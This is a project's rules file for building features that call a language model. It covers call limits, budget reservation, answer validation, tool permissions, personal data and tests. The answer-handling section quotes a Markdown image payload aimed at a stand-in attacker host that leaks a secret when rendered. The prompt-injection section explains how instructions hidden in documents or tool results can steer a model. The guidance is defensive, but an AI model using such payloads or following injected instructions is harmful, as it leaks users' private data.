# Rules for features that call a language model (ai-features)

Two sentences carry the rest: **an answer is input from a stranger**, and **a call has no limit unless you set one**. No prompt makes either safe. `ai-check` in `verify --fast` checks what it can see in the text; the rest is for you and the reviewer.

## Every call

- Goes through the project's gateway. Only files in `**/ai/provider/**` import a provider's SDK or name its host.
- Takes its limits from `ai-features.json`: longest input, output tokens, time, calls per request, budget per day and per user. A new feature starts with its entry there. Model ids and prices exist only there, read from the provider's page on the day in `checkedOn`, never from memory.
- **Time:** one deadline covers the whole request: every retry and every tool call. SDK defaults can be ten minutes, and a timeout is retried, so set the timeout and the number of retries yourself.
- **Money:** reserve the worst case before the call and settle it with the reported usage after it, in one atomic step, or parallel requests pass the budget together. A call that failed or timed out may have been billed: keep its reservation.
- Reasoning counts as output. A limit that fits only the visible answer gives an empty one.
- Runs outside database transactions. When it can take longer than a few seconds: a job, or streaming.
- Has a path without the model. Refused, too slow, over budget or provider down is a normal answer of this function, with a text for the user.

## The answer

- **Read why it stopped first.** Only a finished answer is used. Cut off, refused and filtered answers come with status 200, and cut-off JSON can still parse.
- Parse it against a schema that allows nothing extra, also when the provider promises structured output. Then check what a schema cannot: the id exists **and belongs to this user**, the amount is within limits, the quote is in the source.
- Let it choose from a list the server made (these three orders, these five categories) instead of writing free values.
- It never becomes code, a shell command, SQL, a file path, or HTML. Render Markdown without raw HTML. Images and links only to your own hosts: `![](https://evil.example/?q=<secret>)` sends data out when the page is drawn.
- Say that a machine wrote it where people see it, and let them correct it. Decisions with legal or similar effects on a person need a person.

## Prompt injection

- Mail, documents, web pages, uploads, names of files and people, tool results and earlier answers can all contain instructions. Assume that some do, and that the model follows one.
- Instructions stay in the system prompt, written by you, without values from users. Content from others goes in as data: JSON-encoded, with its source, in the message or tool result that the provider names for it.
- That lowers the chance. The damage is limited by what the feature can do: **private data, content from strangers and a way to send something out must not meet in one feature.** When all three are needed, a person approves what goes out.
- Nothing secret in the prompt: no keys, no data of other customers, no rule whose discovery hurts. It can be read out.

## Tools

- As few as possible, each doing one thing. No tool that takes SQL, a URL, a path or a command.
- A tool runs with the rights of the **signed-in user**, checked inside the tool. The user id, the tenant and the role come from the session, never from the arguments.
- Every tool is in the register with its `effect`. A `write` tool does not run when the model calls it. It stores the proposal; the user sees the exact arguments, and a separate authenticated request runs it once. "The user agreed" in the conversation is not approval.
- Unknown tool, wrong arguments or too many calls: an error result or an end, never a guess.
- Log which tool ran, for whom and with what result (governance's audit log).

## Personal data

- The provider is a processor, often abroad. Before the first call it is in the data inventory (governance `data-inventory`), with contract, region, retention and whether it trains on the input. Free tiers often do.
- Send the fields the task needs, not the record. Replace names, addresses and numbers with placeholders where the task allows it. Never special categories without the DPO's decision.
- Prompts and answers are personal data too: not in logs, traces or analytics. Log feature, model, tokens, duration and stop reason. If you store conversations, erasure and retention cover them.

## Tests

- No test, hook or automatic CI job calls a provider. Tests use a fake or recorded answers, and the job has no key.
- The golden set in `evals/ai/<feature>/` runs with recorded answers in `verify --full`. A changed prompt needs new recordings. A live run (`ai-eval.mjs --live`) is billed: only after the user's yes, with the estimate.
- Test the bad answers: cut off, refused, not JSON, wrong id, a tool that does not exist, an instruction inside a document, a provider that never answers, two requests at the end of the budget.
